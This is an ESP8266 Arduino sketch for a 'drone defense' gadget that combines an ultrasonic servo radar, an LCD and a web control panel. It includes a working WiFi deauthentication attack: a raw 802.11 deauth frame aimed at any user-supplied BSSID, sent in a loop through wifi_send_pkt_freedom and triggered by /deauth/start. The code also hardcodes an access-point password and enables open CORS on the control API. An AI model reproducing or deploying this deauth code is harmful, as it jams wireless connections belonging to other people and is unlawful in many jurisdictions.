/*
 * DRONE DEFENSE SYSTEM - LITE VERSION
 * For systems with limited memory
 * Author: Kareem-3del
 */

#include <ESP8266WiFi.h>
#include <ESP8266WebServer.h>
#include <Servo.h>
#include <Wire.h>
#include <LiquidCrystal_I2C.h>

// PIN DEFINITIONS
#define SERVO_PIN       D4
#define TRIG_PIN        D5
#define ECHO_PIN        D6
#define PIR_PIN         D7
#define BUZZER_PIN      D8
#define LED_ALERT_PIN   D0

// LCD
#define LCD_ADDRESS     0x27
#define LCD_COLS        16
#define LCD_ROWS        2

// CONFIG
const char* AP_SSID = "DroneDefense_AP";
const char* AP_PASS = "defense123";

#define RADAR_STEP          2
#define RADAR_DELAY         30
#define MAX_DISTANCE        400
#define DETECTION_THRESHOLD 100

// OBJECTS
ESP8266WebServer server(80);
Servo radarServo;
LiquidCrystal_I2C lcd(LCD_ADDRESS, LCD_COLS, LCD_ROWS);

// STATE
int currentAngle = 90;
int sweepDirection = 1;
bool systemArmed = true;
bool radarEnabled = true;
bool manualMode = false;
int radarMinAngle = 0;
int radarMaxAngle = 180;

// Radar data buffer
#define RADAR_BUFFER_SIZE 180
int radarData[RADAR_BUFFER_SIZE];

// Detected objects
#define MAX_OBJECTS 5
struct DetectedObject {
    int angle;
    int distance;
    bool active;
};
DetectedObject objects[MAX_OBJECTS];
int objectCount = 0;

// WiFi networks
#define MAX_NETWORKS 20
struct WiFiNet {
    String ssid;
    String bssid;
    int rssi;
    int channel;
    bool isDrone;
};
WiFiNet networks[MAX_NETWORKS];
int networkCount = 0;

// Deauth
bool deauthActive = false;
uint8_t deauthTarget[6] = {0};
int deauthChannel = 1;

// Deauth frame
uint8_t deauthPacket[26] = {
    0xC0, 0x00, 0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00,
    0x01, 0x00
};

// ============================================================================
// SETUP
// ============================================================================
void setup() {
    Serial.begin(115200);
    Serial.println("\n\nDRONE DEFENSE SYSTEM - LITE");

    // Pins
    pinMode(TRIG_PIN, OUTPUT);
    pinMode(ECHO_PIN, INPUT);
    pinMode(PIR_PIN, INPUT);
    pinMode(BUZZER_PIN, OUTPUT);
    pinMode(LED_ALERT_PIN, OUTPUT);

    // LCD
    Wire.begin(D2, D1);
    lcd.init();
    lcd.backlight();
    lcd.setCursor(0, 0);
    lcd.print("DRONE DEFENSE");
    lcd.setCursor(0, 1);
    lcd.print("Starting...");

    // Servo
    radarServo.attach(SERVO_PIN);
    radarServo.write(90);

    // Init radar data
    for (int i = 0; i < RADAR_BUFFER_SIZE; i++) {
        radarData[i] = MAX_DISTANCE;
    }

    // WiFi AP
    WiFi.mode(WIFI_AP_STA);
    WiFi.softAP(AP_SSID, AP_PASS);
    Serial.print("AP IP: ");
    Serial.println(WiFi.softAPIP());

    // Web routes
    setupRoutes();
    server.begin();

    lcd.clear();
    lcd.setCursor(0, 0);
    lcd.print("IP:192.168.4.1");
    lcd.setCursor(0, 1);
    lcd.print("ARMED - READY");

    Serial.println("System Ready!");
}

// ============================================================================
// MAIN LOOP
// ============================================================================
void loop() {
    server.handleClient();

    if (radarEnabled && !manualMode) {
        radarSweep();
    }

    if (deauthActive) {
        sendDeauth();
    }

    delay(10);
}

// ============================================================================
// RADAR FUNCTIONS
// ============================================================================
void radarSweep() {
    static unsigned long lastSweep = 0;
    if (millis() - lastSweep < RADAR_DELAY) return;
    lastSweep = millis();

    // Move servo
    currentAngle += sweepDirection * RADAR_STEP;

    if (currentAngle >= radarMaxAngle) {
        currentAngle = radarMaxAngle;
        sweepDirection = -1;
    } else if (currentAngle <= radarMinAngle) {
        currentAngle = radarMinAngle;
        sweepDirection = 1;
    }

    radarServo.write(currentAngle);

    // Measure distance
    int distance = measureDistance();
    radarData[currentAngle] = distance;

    // Check detection
    if (systemArmed && distance < DETECTION_THRESHOLD) {
        handleDetection(currentAngle, distance);
    }
}

int measureDistance() {
    digitalWrite(TRIG_PIN, LOW);
    delayMicroseconds(2);
    digitalWrite(TRIG_PIN, HIGH);
    delayMicroseconds(10);
    digitalWrite(TRIG_PIN, LOW);

    long duration = pulseIn(ECHO_PIN, HIGH, 30000);
    int distance = duration * 0.034 / 2;

    if (distance <= 0 || distance > MAX_DISTANCE) {
        distance = MAX_DISTANCE;
    }
    return distance;
}

void handleDetection(int angle, int distance) {
    // Add or update object
    bool found = false;
    for (int i = 0; i < objectCount; i++) {
        if (abs(objects[i].angle - angle) < 10) {
            objects[i].distance = distance;
            objects[i].active = true;
            found = true;
            break;
        }
    }

    if (!found && objectCount < MAX_OBJECTS) {
        objects[objectCount].angle = angle;
        objects[objectCount].distance = distance;
        objects[objectCount].active = true;
        objectCount++;

        // Alert
        digitalWrite(LED_ALERT_PIN, HIGH);
        tone(BUZZER_PIN, 2000, 100);

        lcd.setCursor(0, 1);
        lcd.print("OBJECT! ");
        lcd.print(distance);
        lcd.print("cm    ");
    }
}

// ============================================================================
// WIFI SCAN
// ============================================================================
void scanNetworks() {
    networkCount = 0;
    int n = WiFi.scanNetworks();

    for (int i = 0; i < n && networkCount < MAX_NETWORKS; i++) {
        networks[networkCount].ssid = WiFi.SSID(i);
        networks[networkCount].bssid = WiFi.BSSIDstr(i);
        networks[networkCount].rssi = WiFi.RSSI(i);
        networks[networkCount].channel = WiFi.channel(i);
        networks[networkCount].isDrone = isDroneNetwork(WiFi.SSID(i));
        networkCount++;
    }
    WiFi.scanDelete();
}

bool isDroneNetwork(String ssid) {
    ssid.toLowerCase();
    return ssid.indexOf("dji") >= 0 ||
           ssid.indexOf("mavic") >= 0 ||
           ssid.indexOf("phantom") >= 0 ||
           ssid.indexOf("spark") >= 0 ||
           ssid.indexOf("tello") >= 0 ||
           ssid.indexOf("drone") >= 0 ||
           ssid.indexOf("fpv") >= 0;
}

// ============================================================================
// DEAUTH
// ============================================================================
void startDeauth(uint8_t* bssid, int channel) {
    memcpy(deauthTarget, bssid, 6);
    memcpy(&deauthPacket[10], bssid, 6);
    memcpy(&deauthPacket[16], bssid, 6);
    deauthChannel = channel;
    deauthActive = true;

    wifi_set_channel(channel);
    wifi_promiscuous_enable(1);
}

void stopDeauth() {
    deauthActive = false;
    wifi_promiscuous_enable(0);
}

void sendDeauth() {
    for (int i = 0; i < 10; i++) {
        wifi_send_pkt_freedom(deauthPacket, 26, 0);
        delay(1);
    }
}

// ============================================================================
// WEB ROUTES
// ============================================================================
void setupRoutes() {
    server.on("/", handleRoot);
    server.on("/status", handleStatus);
    server.on("/radar", handleRadar);
    server.on("/scan", handleScan);
    server.on("/arm", handleArm);
    server.on("/disarm", handleDisarm);
    server.on("/servo", handleServo);
    server.on("/radar-mode", handleRadarMode);
    server.on("/config", HTTP_POST, handleConfig);
    server.on("/deauth/start", HTTP_POST, handleDeauthStart);
    server.on("/deauth/stop", handleDeauthStop);
    server.on("/scan-single", handleSingleScan);
    server.enableCORS(true);
}

void handleRoot() {
    server.send(200, "text/plain", "Drone Defense System - Lite");
}

void handleStatus() {
    String json = "{";
    json += "\"armed\":" + String(systemArmed ? "true" : "false") + ",";
    json += "\"radarEnabled\":" + String(radarEnabled ? "true" : "false") + ",";
    json += "\"deauthActive\":" + String(deauthActive ? "true" : "false") + ",";
    json += "\"angle\":" + String(currentAngle) + ",";
    json += "\"objects\":[";

    for (int i = 0; i < objectCount; i++) {
        if (objects[i].active) {
            if (i > 0) json += ",";
            json += "{\"angle\":" + String(objects[i].angle);
            json += ",\"distance\":" + String(objects[i].distance);
            json += ",\"moving\":false}";
        }
    }
    json += "]}";

    server.send(200, "application/json", json);
}

void handleRadar() {
    String json = "{\"angle\":" + String(currentAngle);
    json += ",\"direction\":" + String(sweepDirection);
    json += ",\"data\":[";

    int start = max(0, currentAngle - 30);
    int end = min(179, currentAngle + 30);
    bool first = true;

    for (int i = start; i <= end; i++) {
        if (!first) json += ",";
        json += "{\"a\":" + String(i) + ",\"d\":" + String(radarData[i]) + "}";
        first = false;
    }
    json += "]}";

    server.send(200, "application/json", json);
}

void handleScan() {
    scanNetworks();

    String json = "{\"count\":" + String(networkCount) + ",\"networks\":[";

    for (int i = 0; i < networkCount; i++) {
        if (i > 0) json += ",";
        json += "{\"ssid\":\"" + networks[i].ssid + "\"";
        json += ",\"bssid\":\"" + networks[i].bssid + "\"";
        json += ",\"rssi\":" + String(networks[i].rssi);
        json += ",\"channel\":" + String(networks[i].channel);
        json += ",\"isDrone\":" + String(networks[i].isDrone ? "true" : "false") + "}";
    }
    json += "]}";

    server.send(200, "application/json", json);
}

void handleArm() {
    systemArmed = true;
    lcd.setCursor(0, 1);
    lcd.print("ARMED          ");
    server.send(200, "application/json", "{\"status\":\"armed\"}");
}

void handleDisarm() {
    systemArmed = false;
    digitalWrite(LED_ALERT_PIN, LOW);
    noTone(BUZZER_PIN);
    lcd.setCursor(0, 1);
    lcd.print("DISARMED       ");
    server.send(200, "application/json", "{\"status\":\"disarmed\"}");
}

void handleServo() {
    if (server.hasArg("angle")) {
        int angle = server.arg("angle").toInt();
        angle = constrain(angle, 0, 180);
        radarServo.write(angle);
        currentAngle = angle;
        server.send(200, "application/json", "{\"angle\":" + String(angle) + "}");
    } else {
        server.send(400, "application/json", "{\"error\":\"missing angle\"}");
    }
}

void handleRadarMode() {
    if (server.hasArg("mode")) {
        String mode = server.arg("mode");
        if (mode == "manual") {
            manualMode = true;
            radarEnabled = false;
        } else {
            manualMode = false;
            radarEnabled = true;
        }
        server.send(200, "application/json", "{\"mode\":\"" + mode + "\"}");
    }
}

void handleConfig() {
    if (server.hasArg("rangeStart")) {
        radarMinAngle = constrain(server.arg("rangeStart").toInt(), 0, 179);
    }
    if (server.hasArg("rangeEnd")) {
        radarMaxAngle = constrain(server.arg("rangeEnd").toInt(), 1, 180);
    }

    if (radarMinAngle >= radarMaxAngle) {
        radarMinAngle = 0;
        radarMaxAngle = 180;
    }

    server.send(200, "application/json",
        "{\"rangeStart\":" + String(radarMinAngle) +
        ",\"rangeEnd\":" + String(radarMaxAngle) + "}");
}

void handleDeauthStart() {
    if (server.hasArg("bssid") && server.hasArg("channel")) {
        String bssidStr = server.arg("bssid");
        int channel = server.arg("channel").toInt();

        uint8_t bssid[6];
        sscanf(bssidStr.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]);

        startDeauth(bssid, channel);
        server.send(200, "application/json", "{\"status\":\"started\"}");
    } else {
        server.send(400, "application/json", "{\"error\":\"missing params\"}");
    }
}

void handleDeauthStop() {
    stopDeauth();
    server.send(200, "application/json", "{\"status\":\"stopped\"}");
}

void handleSingleScan() {
    int distance = measureDistance();
    radarData[currentAngle] = distance;
    server.send(200, "application/json",
        "{\"angle\":" + String(currentAngle) + ",\"distance\":" + String(distance) + "}");
}
